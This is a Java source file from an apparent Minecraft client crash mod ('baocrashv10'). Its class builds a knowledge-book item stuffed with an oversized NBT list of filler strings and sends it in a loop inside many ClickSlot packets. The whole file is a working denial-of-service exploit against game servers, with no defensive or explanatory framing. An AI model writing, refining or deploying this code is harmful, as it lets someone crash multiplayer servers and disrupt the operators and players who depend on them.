package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList; import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Onyx2 {
    public static void send(int packets, int size, int length) {
        NbtCompound compoundTag = new NbtCompound(); NbtList listTag = new NbtList();
        String filler = "A".repeat(Math.min(length, 1024)); 
        for (int i = 0; i < size; ++i) listTag.add(NbtString.of(filler));
        compoundTag.put("Recipes", listTag);
        ItemStack stack = new ItemStack(Items.KNOWLEDGE_BOOK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(compoundTag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }
}